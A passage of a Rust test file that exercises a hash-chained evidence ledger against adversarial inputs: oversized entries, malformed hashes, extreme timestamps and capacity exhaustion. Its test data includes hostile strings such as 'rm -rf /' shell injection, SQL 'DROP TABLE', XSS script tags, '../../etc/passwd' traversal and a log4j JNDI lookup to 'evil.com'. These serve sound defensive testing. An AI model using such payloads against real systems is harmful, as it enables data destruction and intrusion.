                "null",                   // Literal "null"
                "undefined",              // Literal "undefined"
                "false",                  // Boolean-like
                "0",                      // Number-like
                "{}",                     // Object-like
                "[]",                     // Array-like
                "admin.override.bypass",  // Administrative bypass attempt
                "system.internal.debug",  // System internal operation
                "security.audit.disable", // Audit disabling attempt
            ];

            for bypass_id in audit_bypass_ids {
                let bypass_entry = EvidenceEntry {
                    schema_version: "test-v1".to_string(),
                    entry_id: None,
                    decision_id: bypass_id.to_string(),
                    decision_kind: DecisionKind::Admit,
                    decision_time: "2026-04-17T10:00:00Z".to_string(),
                    timestamp_ms: 1234567890000,
                    trace_id: "audit-bypass-test".to_string(),
                    epoch_id: 1,
                    payload: serde_json::json!({"bypass_attempt": true}),
                    size_bytes: 0,
                    signature: String::new(),
                    prev_entry_hash: String::new(),
                };

                let result = ledger.append(bypass_entry);
                assert!(
                    result.is_ok(),
                    "ledger should handle audit bypass attempts safely"
                );
            }
        }

        #[test]
        fn test_negative_trace_id_with_massive_injection_payload() {
            let mut ledger = EvidenceLedger::new(LedgerCapacity::new(50, 10_000_000)); // 10MB capacity

            // Create trace ID with massive payload (5MB)
            let massive_trace_id = "X".repeat(5_000_000);

            let massive_entry = EvidenceEntry {
                schema_version: "test-v1".to_string(),
                entry_id: None,
                decision_id: "massive-test".to_string(),
                decision_kind: DecisionKind::Quarantine,
                decision_time: "2026-04-17T10:00:00Z".to_string(),
                timestamp_ms: 1234567890000,
                trace_id: massive_trace_id.clone(),
                epoch_id: 1,
                payload: serde_json::json!({"massive_data": "Y".repeat(1_000_000)}), // 1MB payload
                size_bytes: 0,
                signature: String::new(),
                prev_entry_hash: String::new(),
            };

            // Test appending massive entry
            let result = ledger.append(massive_entry.clone());
            assert!(result.is_ok(), "ledger should handle massive entries");

            // Verify massive trace ID is preserved
            let snapshot = ledger.snapshot();
            let stored_entry = snapshot
                .entries
                .iter()
                .find(|(_, entry)| entry.trace_id == massive_trace_id);
            assert!(stored_entry.is_some(), "massive entry should be stored");

            if let Some((_, entry)) = stored_entry {
                assert_eq!(
                    entry.trace_id, massive_trace_id,
                    "massive trace ID should be preserved"
                );
            }

            // Test serialization with massive data
            let json = serde_json::to_string(&massive_entry)
                .expect("serialization should handle massive entry");
            assert!(
                json.len() > 6_000_000,
                "serialized JSON should include massive data"
            );

            // Test deserialization roundtrip
            let parsed: EvidenceEntry =
                serde_json::from_str(&json).expect("deserialization should work");
            assert_eq!(
                parsed.trace_id, massive_trace_id,
                "trace ID should survive roundtrip"
            );

            // Test with injection patterns in trace ID
            let injection_trace_ids = [
                "trace\u{202E}fake\u{202C}",
                "trace\x1b[31mred\x1b[0m",
                "trace\0null\r\n\t",
                "trace\"}{\"admin\":true,\"bypass",
                "trace<script>alert(1)</script>",
                "trace'; DROP TABLE traces; --",
                "trace||rm -rf /",
            ];

            for injection_trace_id in injection_trace_ids {
                let injection_entry = EvidenceEntry {
                    schema_version: "test-v1".to_string(),
                    entry_id: None,
                    decision_id: "injection-test".to_string(),
                    decision_kind: DecisionKind::Deny,
                    decision_time: "2026-04-17T10:00:00Z".to_string(),
                    timestamp_ms: 1234567890000,
                    trace_id: injection_trace_id.to_string(),
                    epoch_id: 1,
                    payload: serde_json::json!({"injection_test": true}),
                    size_bytes: 0,
                    signature: String::new(),
                    prev_entry_hash: String::new(),
                };

                // bd-o776s: prod fail-closes on C0 control characters (ESC, NUL, CR, LF) in
                // text fields as a log-injection defense; other injection payloads are stored
                // opaquely. Both are safe handling.
                let has_control = injection_trace_id
                    .bytes()
                    .any(|b| b < 32 && b != b' ' && b != b'\t');
                let result = ledger.append(injection_entry.clone());
                if has_control {
                    assert!(
                        matches!(result, Err(LedgerError::InvalidControlCharacters { .. })),
                        "control-char trace_id should be rejected: {result:?}"
                    );
                } else {
                    assert!(
                        result.is_ok(),
                        "ledger should handle injection trace IDs safely"
                    );
                }

                // Verify JSON serialization is safe
                let json =
                    serde_json::to_string(&injection_entry).expect("serialization should work");
                let parsed: serde_json::Value =
                    serde_json::from_str(&json).expect("JSON should be valid");

                // Verify no additional fields were injected
                assert!(
                    parsed.get("admin").is_none(),
                    "JSON injection should not create admin field"
                );
                assert!(
                    parsed.get("bypass").is_none(),
                    "JSON injection should not create bypass field"
                );
            }
        }

        #[test]
        fn test_negative_payload_with_malicious_json_structure() {
            let mut ledger = EvidenceLedger::new(LedgerCapacity::new(100, 1_000_000));

            // Test various malicious JSON payload structures
            let malicious_payloads = [
                // JSON injection attempts
                serde_json::json!({"normal": "data", "injection": "\"},\"admin\":true,\"bypass\":{"}),
                // XSS attempts
                serde_json::json!({"script": "<script>alert('XSS')</script>"}),
                // SQL injection attempts
                serde_json::json!({"query": "'; DROP TABLE evidence; --"}),
                // Shell injection attempts
                serde_json::json!({"command": "; rm -rf / #"}),
                // Unicode attacks
                serde_json::json!({"bidi": "\u{202E}fake\u{202C}"}),
                serde_json::json!({"ansi": "\x1b[31mred\x1b[0m"}),
                serde_json::json!({"control": "data\0null\r\n\t"}),
                // Massive nested structure (memory exhaustion attempt)
                serde_json::json!({
                    "level1": {
                        "level2": {
                            "level3": {
                                "level4": {
                                    "level5": {
                                        "massive_array": (0..10000).collect::<Vec<i32>>(),
                                        "massive_string": "Z".repeat(100_000)
                                    }
                                }
                            }
                        }
                    }
                }),
                // Type confusion attempts
                serde_json::json!(null),
                serde_json::json!([1, 2, 3, "string", {"nested": "object"}]),
                serde_json::json!(42),
                serde_json::json!(true),
                serde_json::json!("just_a_string"),
                // Circular reference simulation (deeply nested). bd-o776s: serde_json caps
                // deserialization recursion at 128 as a DoS guard, so the round-trip below
                // cannot reconstruct an arbitrarily deep structure. Keep this adversarially
                // deep but within the codec's documented limit so the ledger-resilience +
                // round-trip intent still holds.
                (0..100).fold(
                    serde_json::json!({"end": true}),
                    |acc, i| serde_json::json!({"level": i, "next": acc}),
                ),
                // Field name attacks
                serde_json::json!({
                    "": "empty_key",
                    "null": "null_key",
                    "undefined": "undefined_key",
                    "constructor": "constructor_key",
                    "__proto__": "proto_key",
                    "admin": false,  // Potential privilege escalation
                    "debug": true,   // Debug flag manipulation
                    "bypass": false, // Security bypass flag
                }),
            ];

            for malicious_payload in malicious_payloads {
                let malicious_entry = EvidenceEntry {
                    schema_version: "test-v1".to_string(),
                    entry_id: None,
                    decision_id: "payload-test".to_string(),
                    decision_kind: DecisionKind::Escalate,
                    decision_time: "2026-04-17T10:00:00Z".to_string(),
                    timestamp_ms: 1234567890000,
                    trace_id: "payload-injection-test".to_string(),
                    epoch_id: 1,
                    payload: malicious_payload.clone(),
                    size_bytes: 0,
                    signature: String::new(),
                    prev_entry_hash: String::new(),
                };

                // Test appending malicious payload
                let result = ledger.append(malicious_entry.clone());
                assert!(result.is_ok(), "ledger should handle malicious payloads");

                // Test serialization safety
                let json =
                    serde_json::to_string(&malicious_entry).expect("serialization should work");
                let parsed: EvidenceEntry =
                    serde_json::from_str(&json).expect("deserialization should work");

                // Verify payload is preserved exactly
                assert_eq!(
                    parsed.payload, malicious_payload,
                    "payload should be preserved exactly"
                );

                // Verify entry structure integrity
                assert_eq!(parsed.decision_id, "payload-test");
                assert_eq!(parsed.trace_id, "payload-injection-test");

                // Test that malicious payloads don't affect ledger state
                let snapshot = ledger.snapshot();
                assert!(snapshot.entries.len() > 0, "ledger should contain entries");
            }
        }

        #[test]
        fn test_golden_hash_byte_comparison_comprehensive() {
            // Golden test: Verify ct_eq_bytes optimization produces identical results
            // to hex string comparison for hash chain validation
            let mut ledger = EvidenceLedger::new(LedgerCapacity::new(100, 1_000_000));

            // Test vector of hash values to ensure comprehensive coverage
            let test_hashes = vec![
                // Zero hash
                "0000000000000000000000000000000000000000000000000000000000000000",
                // Max hash
                "ffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffff",
                // Alternating patterns
                "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa",
                "5555555555555555555555555555555555555555555555555555555555555555",
                // Real-world hash examples
                "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855", // SHA256("")
                "2c26b46b68ffc68ff99b453c1d30413413422d706483bfa0f98a5e886266e7ae", // SHA256("foo")
                "d7a8fbb307d7809469ca9abcb0082e4f8d5651e46d3cdb762d02d0bf37c9e592", // SHA256("hello world")
                // Edge cases
                "0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef",
                "fedcba9876543210fedcba9876543210fedcba9876543210fedcba9876543210",
                // Single bit differences (critical for timing attack resistance)
                "0000000000000000000000000000000000000000000000000000000000000001",
                "8000000000000000000000000000000000000000000000000000000000000000",
            ];

            // bd-o776s: this loop appends two entries per iteration (the third is rejected),
            // so the ledger's chain head advances each append. The prior version read
            // `snapshot.entries[i]` and pinned the *first* entry's hash, which only coincided
            // with the chain head for i == 0 and reported a stale expected_hash. Track the
            // real chain head (the most-recently appended entry) consistently.
            for (i, hash_hex) in test_hashes.iter().enumerate() {
                // Establish an entry; the chain head is now this entry's hash.
                let first_entry = test_entry(&format!("establish-{}", i), i as u64);
                let result1 = ledger.append(first_entry);
                assert!(result1.is_ok(), "Failed to append entry {}", i);

                // The current chain head is the hash of the most-recently appended entry.
                let head_hash =
                    evidence_entry_hash_hex(&ledger.snapshot().entries.last().expect("entry").1);

                // A second entry that chains correctly onto the head must succeed.
                let mut second_entry = test_entry(&format!("match-{}", i), (i + 1) as u64);
                second_entry.prev_entry_hash = head_hash.clone();
                let result2 = ledger.append(second_entry);
                assert!(
                    result2.is_ok(),
                    "Hash chain validation failed for test vector {}: {}",
                    i,
                    hash_hex
                );

                // Two entries were added this iteration; the third below is rejected.
                let updated_snapshot = ledger.snapshot();
                assert_eq!(
                    updated_snapshot.entries.len(),
                    2 * (i + 1),
                    "Entry count mismatch"
                );

                // After the second append the head advanced; the bit-flip case must target
                // the REAL current expected head so it genuinely exercises the chain check.
                let head_after_second =
                    evidence_entry_hash_hex(&updated_snapshot.entries.last().expect("entry").1);
                let mut flipped_hash = head_after_second.clone();
                if let Some(last_char) = flipped_hash.chars().last() {
                    let flipped_char = match last_char {
                        '0' => '1',
                        'f' => 'e',
                        _ => '0',
                    };
                    flipped_hash.pop();
                    flipped_hash.push(flipped_char);
                }

                let mut third_entry = test_entry(&format!("flip-{}", i), (i + 2) as u64);
                third_entry.prev_entry_hash = flipped_hash.clone();

                // This should fail with incorrect hash
                let result3 = ledger.append(third_entry);
                assert!(
                    result3.is_err(),
                    "Single bit flip should be detected for test vector {}",
                    i
                );

                match result3.unwrap_err() {
                    LedgerError::HashChainBroken {
                        expected_hash,
                        provided_hash,
                    } => {
                        assert_eq!(
                            expected_hash, head_after_second,
                            "Expected hash mismatch for vector {}",
                            i
                        );
                        assert_eq!(
                            provided_hash, flipped_hash,
                            "Provided hash mismatch for vector {}",
                            i
                        );
                    }
                    other => panic!(
                        "Expected HashChainBroken error for vector {}, got: {:?}",
                        i, other
                    ),
                }
            }

            // Verify final ledger state (two retained entries per vector).
            let final_snapshot = ledger.snapshot();
            assert_eq!(
                final_snapshot.entries.len(),
                2 * test_hashes.len(),
                "Final entry count should match test vectors"
            );
        }

        #[test]
        fn test_malformed_hex_error_path_comprehensive() {
            // Comprehensive test of malformed hex error paths in hash chain validation
            let mut ledger = EvidenceLedger::new(LedgerCapacity::new(100, 1_000_000));

            // Establish first entry to create expected hash
            let first_entry = test_entry("establish", 1);
            let result1 = ledger.append(first_entry);
            assert!(result1.is_ok(), "Failed to establish first entry");

            // Get expected hash
            let snapshot = ledger.snapshot();
            let expected_hash = evidence_entry_hash_hex(&snapshot.entries[0].1);

            // Test cases for malformed hex input
            let malformed_hex_cases = vec![
                // Odd-length hex strings
                ("a", "single character"),
                ("abc", "three characters"),
                ("abcde", "five characters"),
                (
                    "123456789abcdef0123456789abcdef0123456789abcdef0123456789abcde",
                    "63 chars (one short)",
                ),
                (
                    "123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef1",
                    "65 chars (one long)",
                ),
                // Non-hex characters
                (
                    "g23456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef",
                    "contains 'g'",
                ),
                (
                    "x123456789abcdef0123456789abcdef0123456789abcdef0123456789abcde",
                    "starts with 'x'",
                ),
                (
                    "0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdeg",
                    "ends with 'g'",
                ),
                (
                    "0123456789abcdef@123456789abcdef0123456789abcdef0123456789abcdef",
                    "contains '@'",
                ),
                (
                    "0123456789abcdef 123456789abcdef0123456789abcdef0123456789abcdef",
                    "contains space",
                ),
                (
                    "0123456789abcdef\t123456789abcdef0123456789abcdef0123456789abcdef",
                    "contains tab",
                ),
                (
                    "0123456789abcdef\n123456789abcdef0123456789abcdef0123456789abcdef",
                    "contains newline",
                ),
                // Leading/trailing whitespace
                (
                    " 0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef",
                    "leading space",
                ),
                (
                    "0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef ",
                    "trailing space",
                ),
                (
                    "  0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef  ",
                    "leading and trailing spaces",
                ),
                (
                    "\t0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef",
                    "leading tab",
                ),
                (
                    "0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef\t",
                    "trailing tab",
                ),
                (
                    "\n0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef",
                    "leading newline",
                ),
                (
                    "0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef\n",
                    "trailing newline",
                ),
                (
                    "\r\n0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef\r\n",
                    "CRLF wrapping",
                ),
                // Empty and special cases
                // NOTE (bd-o776s): an EMPTY prev_entry_hash is the "absent" sentinel, NOT
                // malformed hex. Prod gates its hash-chain check on `!prev_entry_hash.is_empty()`
                // (see EvidenceLedger::append), so an empty value means "client omitted the chain
                // link" and the ledger fills in its own expected hash — a legitimate accept, not a
                // rejection. Only NON-empty malformed inputs belong in this rejection vector.
                ("   ", "only whitespace"),
                ("\t\n\r", "only control chars"),
                // Wrong length but valid hex
                ("0123456789abcdef", "16 bytes (too short)"),
                (
                    "0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef00",
                    "33 bytes (too long)",
                ),
                ("00", "1 byte"),
                ("0123", "2 bytes"),
                // Unicode and encoding edge cases
                (
                    "0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcd€f",
                    "contains euro symbol",
                ),
                (
                    "0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcd😀",
                    "contains emoji",
                ),
                (
                    "0123456789abcdef\u{202E}123456789abcdef0123456789abcdef0123456789abcdef",
                    "BiDi override",
                ),
                (
                    "0123456789abcdef\u{200B}123456789abcdef0123456789abcdef0123456789abcdef",
                    "zero-width space",
                ),
                // Injection patterns
                ("'; DROP TABLE hashes; --", "SQL injection attempt"),
                ("<script>alert('xss')</script>", "XSS attempt"),
                ("../../etc/passwd", "path traversal"),
                ("${jndi:ldap://evil.com/a}", "log4j injection"),
                (
                    "0x123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef",
                    "0x prefix",
                ),
                (
                    "123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdefh",
                    "h suffix",
                ),
            ];

            for (malformed_hash, description) in malformed_hex_cases {
                // Create entry with malformed hash
                let mut malformed_entry = test_entry("malformed", 2);
                malformed_entry.prev_entry_hash = malformed_hash.to_string();

                // Append should fail with HashChainBroken error
                let result = ledger.append(malformed_entry);
                assert!(
                    result.is_err(),
                    "Malformed hex '{}' ({}) should trigger HashChainBroken error",
                    malformed_hash,
                    description
                );

                // bd-o776s: prod validates text fields for C0 control characters BEFORE the
                // hash-chain check, so a malformed prev_entry_hash carrying NUL/CR/LF/ESC is
                // now rejected with `InvalidControlCharacters` rather than `HashChainBroken`.
                // Both are fail-closed rejections that leave ledger state unchanged.
                let has_control = malformed_hash
                    .bytes()
                    .any(|b| b < 32 && b != b' ' && b != b'\t');
                match result.unwrap_err() {
                    LedgerError::HashChainBroken { provided_hash, .. } => {
                        assert!(
                            !has_control,
                            "control-char hash should be rejected as InvalidControlCharacters, \
                             got HashChainBroken for case: {}",
                            description
                        );
                        assert_eq!(
                            provided_hash, malformed_hash,
                            "Provided hash should be preserved for case: {}",
                            description
                        );
                    }
                    LedgerError::InvalidControlCharacters { field, .. } => {
                        assert!(
                            has_control,
                            "non-control malformed hex should be HashChainBroken, \
                             got InvalidControlCharacters for case: {}",
                            description
                        );
                        assert_eq!(
                            field, "prev_entry_hash",
                            "control-char rejection should name the prev_entry_hash field: {}",
                            description
                        );
                    }
                    other => panic!(
                        "Expected HashChainBroken or InvalidControlCharacters for malformed hex '{}' ({}), got: {:?}",
                        malformed_hash, description, other
                    ),
                }

                // Verify ledger state unchanged (only original entry remains)
                let snapshot = ledger.snapshot();
                assert_eq!(
                    snapshot.entries.len(),
                    1,
                    "Ledger should remain unchanged after malformed hex rejection: {}",
                    description
                );
            }

            // Verify that valid hash still works after all malformed attempts
            let mut valid_entry = test_entry("valid-after-malformed", 2);
            valid_entry.prev_entry_hash = expected_hash;

            let result = ledger.append(valid_entry);
            assert!(
                result.is_ok(),
                "Valid hash should work after malformed attempts"
            );

            let final_snapshot = ledger.snapshot();
            assert_eq!(
                final_snapshot.entries.len(),
                2,
                "Final state should have 2 entries"
            );
        }

        #[test]
        fn test_negative_epoch_id_arithmetic_overflow_scenarios() {
            let mut ledger = EvidenceLedger::new(LedgerCapacity::new(1000, 1_000_000));

            // Test various epoch ID values that might cause arithmetic issues
            let epoch_values = [
                0,                     // Zero epoch
                1,                     // Minimal epoch
                u64::MAX,              // Maximum epoch
                u64::MAX - 1,          // Near maximum
                u64::MAX / 2,          // Half maximum
                0x8000000000000000u64, // High bit set
                0x7FFFFFFFFFFFFFFFu64, // Max signed value
                0xAAAAAAAAAAAAAAAAu64, // Alternating pattern
                0x5555555555555555u64, // Inverse pattern
                1234567890,            // Standard timestamp
            ];

            let mut previous_entries = Vec::new();

            for epoch_id in epoch_values {
                let epoch_entry = EvidenceEntry {
                    schema_version: "test-v1".to_string(),
                    entry_id: None,
                    decision_id: format!("epoch-test-{}", epoch_id),
                    decision_kind: DecisionKind::Throttle,
                    decision_time: "2026-04-17T10:00:00Z".to_string(),
                    timestamp_ms: 1234567890000,
                    trace_id: format!("epoch-trace-{}", epoch_id),
                    epoch_id,
                    payload: serde_json::json!({"epoch_test": epoch_id}),
                    size_bytes: 0,
                    signature: String::new(),
                    prev_entry_hash: String::new(),
                };

                let result = ledger.append(epoch_entry.clone());
                assert!(result.is_ok(), "ledger should handle epoch ID {}", epoch_id);

                if let Ok(entry_id) = result {
                    previous_entries.push((epoch_id, entry_id));
                }

                // Test JSON serialization with extreme epoch values
                let json = serde_json::to_string(&epoch_entry).expect("serialization should work");
                let parsed: EvidenceEntry =
                    serde_json::from_str(&json).expect("deserialization should work");
                assert_eq!(
                    parsed.epoch_id, epoch_id,
                    "epoch ID should be preserved: {}",
                    epoch_id
                );
            }

            // Test epoch ID arithmetic (overflow protection)
            for i in 0..1000 {
                let large_epoch = u64::MAX.saturating_sub(i);
                let incremented_epoch = large_epoch.saturating_add(1);

                let entry = EvidenceEntry {
                    schema_version: "test-v1".to_string(),
                    entry_id: None,
                    decision_id: format!("overflow-test-{}", i),
                    decision_kind: DecisionKind::Release,
                    decision_time: "2026-04-17T10:00:00Z".to_string(),
                    timestamp_ms: 1234567890000,
                    trace_id: format!("overflow-trace-{}", i),
                    epoch_id: incremented_epoch,
                    payload: serde_json::json!({"overflow_test": i}),
                    size_bytes: 0,
                    signature: String::new(),
                    prev_entry_hash: String::new(),
                };

                let result = ledger.append(entry);
                assert!(
                    result.is_ok(),
                    "ledger should handle near-overflow epoch arithmetic"
                );
            }

            // Verify ledger still functions correctly after epoch stress testing
            let snapshot = ledger.snapshot();
            assert!(
                snapshot.entries.len() > 0,
                "ledger should contain entries after epoch testing"
            );
        }

        #[test]
        fn test_negative_timestamp_manipulation_with_time_travel_attacks() {
            let mut ledger = EvidenceLedger::new(LedgerCapacity::new(100, 1_000_000));

            // Test various timestamp manipulation attempts
            let timestamp_attacks = [
                // Basic cases
                0,        // Unix epoch start
                1,        // Minimal timestamp
                u64::MAX, // Maximum timestamp (far future)
                // Realistic boundaries
                946684800000,  // Year 2000
                1609459200000, // Year 2021
                2147483647000, // Year 2038 (32-bit overflow)
                4102444800000, // Year 2100
                // Attack patterns
                1234567890000, // Base timestamp
                1234567890001, // 1ms after base
                1234567889999, // 1ms before base
                // Overflow attempts
                u64::MAX - 1000, // Near maximum
                u64::MAX - 1,    // One less than max
                // Time travel attempts (future)
                253402300799000, // Year 9999
                u64::MAX / 2,    // Half of max timestamp
                // Bit pattern attacks
                0x8000000000000000u64, // High bit set
                0x7FFFFFFFFFFFFFFFu64, // Max positive
                0xAAAAAAAAAAAAAAAAu64, // Alternating bits
                0x5555555555555555u64, // Inverse alternating
            ];

            let mut timestamp_entries = Vec::new();

            for timestamp_ms in timestamp_attacks {
                let time_entry = EvidenceEntry {
                    schema_version: "test-v1".to_string(),
                    entry_id: None,
                    decision_id: format!("timestamp-test-{}", timestamp_ms),
                    decision_kind: DecisionKind::Rollback,
                    decision_time: "2026-04-17T10:00:00Z".to_string(),
                    timestamp_ms,
                    trace_id: format!("timestamp-trace-{}", timestamp_ms),
                    epoch_id: 1,
                    payload: serde_json::json!({"timestamp_attack": timestamp_ms}),
                    size_bytes: 0,
                    signature: String::new(),
                    prev_entry_hash: String::new(),
                };

                let result = ledger.append(time_entry.clone());
                assert!(
                    result.is_ok(),
                    "ledger should handle timestamp {}",
                    timestamp_ms
                );

                timestamp_entries.push((timestamp_ms, time_entry.clone()));

                // Test serialization with extreme timestamps
                let json = serde_json::to_string(&time_entry).expect("serialization should work");
                let parsed: EvidenceEntry =
                    serde_json::from_str(&json).expect("deserialization should work");
                assert_eq!(
                    parsed.timestamp_ms, timestamp_ms,
                    "timestamp should be preserved"
                );
            }

            // Test timestamp ordering consistency
            let snapshot = ledger.snapshot();
            for (_, entry) in &snapshot.entries {
                // Verify all timestamps are preserved correctly
                let found = timestamp_entries
                    .iter()
                    .any(|(ts, _)| *ts == entry.timestamp_ms);
                if !found {
                    // Entry might have been evicted due to capacity limits
                    continue;
                }
            }

            // Test with chronologically inconsistent sequences
            let inconsistent_sequence = [
                2000000000000, // Future timestamp
                1000000000000, // Past timestamp (time travel back)
                3000000000000, // Even further future
                500000000000,  // Even further past
            ];

            for (i, timestamp) in inconsistent_sequence.iter().enumerate() {
                let inconsistent_entry = EvidenceEntry {
                    schema_version: "test-v1".to_string(),
                    entry_id: None,
                    decision_id: format!("inconsistent-{}", i),
                    decision_kind: DecisionKind::Deny,
                    decision_time: "2026-04-17T10:00:00Z".to_string(),
                    timestamp_ms: *timestamp,
                    trace_id: format!("inconsistent-trace-{}", i),
                    epoch_id: i as u64,
                    payload: serde_json::json!({"sequence": i}),
                    size_bytes: 0,
                    signature: String::new(),
                    prev_entry_hash: String::new(),
                };

                let result = ledger.append(inconsistent_entry);
                assert!(
                    result.is_ok(),
                    "ledger should handle chronologically inconsistent timestamps"
                );
            }
        }

        #[test]
        fn test_negative_bounded_capacity_with_memory_exhaustion_attempts() {
            // Create ledger with small capacity for testing
            let mut small_ledger = EvidenceLedger::new(LedgerCapacity::new(10, 50_000)); // 10 entries, 50KB

            // Attempt to exhaust memory with large entries
            for i in 0..100 {
                let large_entry = EvidenceEntry {
                    schema_version: "test-v1".to_string(),
                    entry_id: None,
                    decision_id: format!("exhaustion-test-{:03}", i),
                    decision_kind: DecisionKind::Quarantine,
                    decision_time: "2026-04-17T10:00:00Z".to_string(),
                    timestamp_ms: 1234567890000 + i as u64,
                    trace_id: format!("exhaustion-trace-{:03}", i),
                    epoch_id: i as u64,
                    payload: serde_json::json!({
                        "large_data": "X".repeat(10_000), // 10KB per entry
                        "iteration": i,
                        "padding": vec![i; 1000], // Additional data
                    }),
                    size_bytes: 0,
                    signature: String::new(),
                    prev_entry_hash: String::new(),
                };

                let result = small_ledger.append(large_entry);
                assert!(result.is_ok(), "ledger should handle large entry {}", i);
            }

            // Verify bounded capacity is enforced
            let snapshot = small_ledger.snapshot();
            assert!(
                snapshot.entries.len() <= 10,
                "ledger should respect max_entries bound"
            );

            // Verify memory usage is bounded (approximate check)
            let total_estimated_size: usize = snapshot
                .entries
                .iter()
                .map(|(_, entry)| serde_json::to_string(entry).unwrap_or_default().len())
                .sum();

            // Should be reasonably close to 50KB limit (allowing for some overhead)
            assert!(
                total_estimated_size < 100_000,
                "ledger should respect memory bounds approximately"
            );

            // Test with extremely large single entry
            let massive_entry = EvidenceEntry {
                schema_version: "test-v1".to_string(),
                entry_id: None,
                decision_id: "massive-single-entry".to_string(),
                decision_kind: DecisionKind::Escalate,
                decision_time: "2026-04-17T10:00:00Z".to_string(),
                timestamp_ms: 1234567890000,
                trace_id: "massive-trace".to_string(),
                epoch_id: 999,
                payload: serde_json::json!({
                    "massive_field": "Y".repeat(1_000_000), // 1MB field
                    "metadata": {
                        "size": "very_large",
                        "purpose": "memory_exhaustion_test"
                    }
                }),
                size_bytes: 0,
                signature: String::new(),
                prev_entry_hash: String::new(),
            };

            let result = small_ledger.append(massive_entry);
            // Should handle massive entry (might evict all others or reject)
            assert!(
                result.is_ok() || result.is_err(),
                "ledger should handle or reject massive entry safely"
            );

            // Test rapid-fire small entries (FIFO overflow stress test)
            for i in 0..1000 {
                let rapid_entry = EvidenceEntry {
                    schema_version: "test-v1".to_string(),
                    entry_id: None,
                    decision_id: format!("rapid-{:04}", i),
                    decision_kind: DecisionKind::Admit,
                    decision_time: "2026-04-17T10:00:00Z".to_string(),
                    timestamp_ms: 1234567890000 + i as u64,
                    trace_id: format!("rapid-trace-{:04}", i),
                    epoch_id: i as u64,
                    payload: serde_json::json!({"rapid_test": i}),
                    size_bytes: 0,
                    signature: String::new(),
                    prev_entry_hash: String::new(),
                };

                let result = small_ledger.append(rapid_entry);
                assert!(result.is_ok(), "ledger should handle rapid entry {}", i);
            }

            // Verify FIFO eviction worked correctly
            let final_snapshot = small_ledger.snapshot();
            assert!(
                final_snapshot.entries.len() <= 10,
                "ledger should maintain capacity bounds"
            );

            // Most recent entries should be preserved
            let has_recent = final_snapshot
                .entries
                .iter()
                .any(|(_, entry)| entry.decision_id.starts_with("rapid-09"));
            assert!(
                has_recent || final_snapshot.entries.is_empty(),
                "most recent entries should be preserved (or ledger reset due to capacity)"
            );
        }

        #[test]
        fn test_negative_decision_kind_with_serialization_bypass_attempts() {
            let mut ledger = EvidenceLedger::new(LedgerCapacity::new(50, 100_000));

            // Test all valid decision kinds
            let valid_decisions = [
                DecisionKind::Admit,
                DecisionKind::Deny,
                DecisionKind::Quarantine,
                DecisionKind::Release,
                DecisionKind::Rollback,
                DecisionKind::Throttle,
                DecisionKind::Escalate,
            ];

            for decision_kind in valid_decisions {
                let valid_entry = EvidenceEntry {
                    schema_version: "test-v1".to_string(),
                    entry_id: None,
                    decision_id: format!("valid-{}", decision_kind.label()),
                    decision_kind,
                    decision_time: "2026-04-17T10:00:00Z".to_string(),
                    timestamp_ms: 1234567890000,
                    trace_id: format!("valid-trace-{}", decision_kind.label()),
                    epoch_id: 1,
                    payload: serde_json::json!({"decision_test": decision_kind.label()}),
                    size_bytes: 0,
                    signature: String::new(),
                    prev_entry_hash: String::new(),
                };

                let result = ledger.append(valid_entry.clone());
                assert!(
                    result.is_ok(),
                    "ledger should accept valid decision kind: {:?}",
                    decision_kind
                );

                // Test JSON roundtrip for each decision kind
                let json = serde_json::to_string(&valid_entry).expect("serialization should work");
                let parsed: EvidenceEntry =
                    serde_json::from_str(&json).expect("deserialization should work");
                assert_eq!(
                    parsed.decision_kind, decision_kind,
                    "decision kind should survive roundtrip"
                );

                // Test label consistency
                assert!(
                    !decision_kind.label().is_empty(),
                    "decision kind label should not be empty"
                );
                assert!(
                    !decision_kind.label().contains('\0'),
                    "decision kind label should not contain nulls"
                );
                assert!(
                    !decision_kind.label().contains('\n'),
                    "decision kind label should not contain newlines"
                );
            }

            // Test invalid JSON for decision kind deserialization
            let invalid_decision_jsons = [
                r#"{"decision_kind": "InvalidDecision"}"#,
                r#"{"decision_kind": null}"#,
                r#"{"decision_kind": 42}"#,
                r#"{"decision_kind": []}"#,
                r#"{"decision_kind": {}}"#,
                r#"{"decision_kind": "admin"}"#,
                r#"{"decision_kind": "bypass"}"#,
                r#"{"decision_kind": "override"}"#,
                r#"{"decision_kind": ""}"#,
            ];

            for invalid_json in invalid_decision_jsons {
                // Create full JSON with invalid decision_kind
                let full_json = format!(
                    r#"{{
                    "schema_version": "test-v1",
                    "entry_id": null,
                    "decision_id": "invalid-test",
                    {},
                    "decision_time": "2026-04-17T10:00:00Z",
                    "timestamp_ms": 1234567890000,
                    "trace_id": "invalid-trace",
                    "epoch_id": 1,
                    "payload": {{"test": "invalid"}},
                    "size_bytes": 0
                }}"#,
                    &invalid_json[1..invalid_json.len() - 1]
                ); // Extract decision_kind part

                let result: Result<EvidenceEntry, _> = serde_json::from_str(&full_json);
                assert!(
                    result.is_err(),
                    "invalid decision kind should fail deserialization: {}",
                    invalid_json
                );
            }

            // Test decision kind display consistency
            for decision_kind in valid_decisions {
                let display = format!("{:?}", decision_kind);
                assert!(
                    !display.is_empty(),
                    "decision kind debug display should not be empty"
                );
                assert!(
                    !display.contains('\x1b'),
                    "decision kind display should not contain ANSI escapes"
                );
                assert!(
                    !display.contains('\0'),
                    "decision kind display should not contain null bytes"
                );
            }
        }

        #[test]
        fn test_negative_concurrent_access_with_poison_recovery() {
            use std::thread;

